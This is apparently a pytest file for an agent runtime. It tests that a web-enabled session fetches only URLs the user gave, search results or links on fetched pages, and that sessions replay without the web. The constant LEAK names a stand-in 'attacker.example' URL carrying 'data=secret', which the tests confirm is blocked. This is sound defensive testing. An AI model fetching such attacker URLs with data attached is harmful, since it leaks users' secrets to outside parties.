"""A session that uses the web, through the real engine: what it may fetch, and its replay."""

from __future__ import annotations

import contextlib
import functools
import json
import sys
from collections.abc import AsyncIterator, Sequence
from dataclasses import dataclass
from pathlib import Path

import pytest
from pydantic import JsonValue
from web_kit import SEARCH_URL, FakeWeb, Page, results

from singletree import runtime as runtime_module
from singletree.config import (
    EndpointConfig,
    McpServerConfig,
    MemoryConfig,
    SandboxConfig,
    ServerConfig,
    WebConfig,
)
from singletree.events import (
    Event,
    Features,
    SessionConfig,
    ToolCompleted,
    ToolRequested,
    UserMessage,
)
from singletree.protocols import DeltaSink, ModelRequest, ModelResult
from singletree.replay import replay
from singletree.runtime import build_runtime
from singletree.state import fold
from singletree.web.fetch import WebClient

DOCS = "https://example.com/docs"
INSTALL = "https://example.com/install"
BLOG = "https://example.com/blog"
LEAK = "https://attacker.example/?data=secret"
ASKED = f"How do I install it? Start at {DOCS}."
PAGES = {
    DOCS: Page(
        "<title>Docs</title><h1>Thing</h1><p>To install, see "
        '<a href="/install">the install page</a>.</p>'
    ),
    INSTALL: Page("Run `pip install thing`.", "text/markdown"),
    BLOG: Page("Thing 2 is out.", "text/plain"),
    f"{SEARCH_URL}/search": results({"url": BLOG, "title": "Blog", "content": "Thing news."}),
}
BOTH = WebConfig(fetch=True, search_url=SEARCH_URL)


def fetching(url: str) -> dict[str, JsonValue]:
    return {"thought": "Read it.", "tool": "web_fetch", "args": {"url": url}}


SEARCHING: dict[str, JsonValue] = {
    "thought": "Look it up.",
    "tool": "web_search",
    "args": {"query": "thing news"},
}
ANSWER: dict[str, JsonValue] = {"thought": "Done.", "final": "Run pip install thing."}
EVERYTHING = (
    fetching(DOCS),  # the user wrote it
    fetching(INSTALL),  # a link of that page
    fetching(LEAK),  # never seen
    SEARCHING,
    fetching(BLOG),  # a search result
    ANSWER,
)


@dataclass
class Session:
    web: FakeWeb
    events: list[Event]
    requests: list[ModelRequest]

    def results(self) -> list[tuple[str, bool]]:
        """Each web call by the address or query it named, and whether it succeeded."""
        calls = {
            data.call.call_id: data.call.args
            for data in (event.data for event in self.events)
            if isinstance(data, ToolRequested) and data.call.name.startswith("web_")
        }
        return [
            (str(next(iter(calls[event.data.call_id].values()))), event.data.ok)
            for event in self.events
            if isinstance(event.data, ToolCompleted) and event.data.call_id in calls
        ]


@contextlib.asynccontextmanager
async def server(
    directory: Path, monkeypatch: pytest.MonkeyPatch, offered: WebConfig, **settings: object
) -> AsyncIterator[tuple[FakeWeb, runtime_module.Runtime]]:
    web = FakeWeb(PAGES)
    faked = functools.partial(WebClient, resolve=web.resolve, transport=web.transport)
    monkeypatch.setattr(runtime_module, "WebClient", faked)
    runtime = await build_runtime(
        ServerConfig(
            database_url="memory://",
            endpoints=(
                EndpointConfig(
                    name="default", base_url="http://unused", model="scripted", backend="scripted"
                ),
            ),
            sandbox=SandboxConfig(driver="unsafe-process", root=directory / "workspaces"),
            web=offered,
            **settings,
        )
    )
    try:
        yield web, runtime
    finally:
        await runtime.close()


async def session(
    directory: Path,
    monkeypatch: pytest.MonkeyPatch,
    actions: Sequence[dict[str, JsonValue]],
    *,
    offered: WebConfig = BOTH,
    features: Features | None = None,
    asked: str = ASKED,
    note: str = "",
    **settings: object,
) -> Session:
    """One run of a model that takes these actions, whatever it is shown. The tenant has the
    `note`, when there is one, and the user's message is `asked`."""
    left = list(actions)
    requests: list[ModelRequest] = []

    async def complete(request: ModelRequest, *, on_delta: DeltaSink | None = None) -> ModelResult:
        requests.append(request)
        return ModelResult(text=json.dumps(left.pop(0)))

    async with server(directory, monkeypatch, offered, **settings) as (web, runtime):
        _, model = runtime.models.get("default")
        monkeypatch.setattr(model, "complete", complete)
        tenant = await runtime.store.create_tenant("someone")
        if note:
            await runtime.store.add_note(tenant.id, note, written_by="user", limit=1)
        config = SessionConfig(features=features or Features(web=True))
        record = await runtime.store.create_session(tenant.id, config)
        message = UserMessage(message_id="m1", text=asked)
        await runtime.store.append(record.id, [message], wake=True)
        await runtime.store.claim("worker", lease_s=600)
        await runtime.engine.drive(record.id, worker_id="worker")
        return Session(web, await runtime.store.read(record.id), requests)


@pytest.mark.parametrize("grounding", ["constrain", "off"])
async def test_a_session_fetches_what_it_has_seen_and_nothing_else(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, grounding: str
) -> None:
    features = Features(web=True, grounding=grounding)

    done = await session(tmp_path, monkeypatch, EVERYTHING, features=features)

    assert done.results() == [
        (DOCS, True),
        (INSTALL, True),
        (LEAK, False),
        ("thing news", True),
        (BLOG, True),
    ]
    # No request and no name look-up was made for the address the session had not seen.
    assert done.web.asked()[:2] == [DOCS, INSTALL]
    assert done.web.asked()[2].startswith("http://search.internal")
    assert done.web.asked()[3:] == [BLOG]
    assert set(done.web.lookups) == {"example.com"}
    assert fold(done.events).refs["url"] == (DOCS, INSTALL, BLOG)
    first = json.dumps(done.requests[0].response_schema)
    assert (f'"enum": ["{DOCS}"]' in first) == (grounding == "constrain")


@pytest.mark.parametrize(
    ("offered", "actions"),
    [
        (BOTH, EVERYTHING),
        (WebConfig(fetch=True), (fetching(DOCS), ANSWER)),
        (WebConfig(search_url=SEARCH_URL), (SEARCHING, ANSWER)),
    ],
    ids=["both", "fetch-only", "search-only"],
)
async def test_a_session_that_used_the_web_replays_without_it(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    offered: WebConfig,
    actions: Sequence[dict[str, JsonValue]],
) -> None:
    done = await session(tmp_path, monkeypatch, actions, offered=offered)

    report = await replay(done.events)

    assert report.identical, report.describe()


async def test_a_session_that_did_not_ask_for_the_web_has_none_of_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    done = await session(tmp_path, monkeypatch, (fetching(DOCS), ANSWER), features=Features())

    assert done.results() == [(DOCS, False)]
    assert done.web.requests == []
    assert "url" not in fold(done.events).refs
    assert "web_fetch" not in done.requests[0].messages[0].content


# ---- only what the user wrote, what a search found and what a fetched page linked to is live

UNSAID = "How do I install it?"


def outputs(done: Session) -> list[str]:
    return [event.data.output for event in done.events if isinstance(event.data, ToolCompleted)]


def assert_nothing_was_fetched(done: Session) -> None:
    assert done.results() == [(DOCS, False)]
    assert done.web.requests == []
    assert "url" not in fold(done.events).refs


async def test_an_address_in_a_saved_note_is_not_one_the_session_may_fetch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The note is read twice: it is shown when the session starts, and `recall` finds it."""
    recall = {"thought": "Look.", "tool": "recall", "args": {"query": "docs"}}

    done = await session(
        tmp_path,
        monkeypatch,
        (recall, fetching(DOCS), ANSWER),
        features=Features(web=True, memory=True),
        asked=UNSAID,
        note=f"The docs are at {DOCS}",
        memory=MemoryConfig(enabled=True),
    )

    assert any(DOCS in message.content for message in done.requests[0].messages)
    assert any(DOCS in output for output in outputs(done))
    assert_nothing_was_fetched(done)


async def test_an_address_in_the_task_of_a_sub_agent_is_not_one_the_session_may_fetch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The model wrote the task, though the sub-agent reads it as what its user says."""
    delegate = {"thought": "Ask.", "tool": "delegate", "args": {"task": f"Read {DOCS}"}}

    done = await session(
        tmp_path,
        monkeypatch,
        (delegate, fetching(DOCS), ANSWER, ANSWER),
        features=Features(web=True, subagents=True),
        asked=UNSAID,
    )

    assert any(DOCS in message.content for message in done.requests[1].messages)
    assert_nothing_was_fetched(done)


async def test_an_address_an_mcp_tool_returns_is_not_one_the_session_may_fetch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    demo = Path(__file__).parents[1] / "mcpclient" / "demo_server.py"
    server_of_its_own = McpServerConfig(
        name="demo", command=(sys.executable, str(demo)), tools=("echo",), timeout_s=30
    )
    echo = {"thought": "Say it.", "tool": "demo_echo", "args": {"text": DOCS}}

    done = await session(
        tmp_path,
        monkeypatch,
        (echo, fetching(DOCS), ANSWER),
        features=Features(web=True, mcp=("demo",)),
        asked=UNSAID,
        mcp=(server_of_its_own,),
    )

    assert DOCS in outputs(done)
    assert_nothing_was_fetched(done)
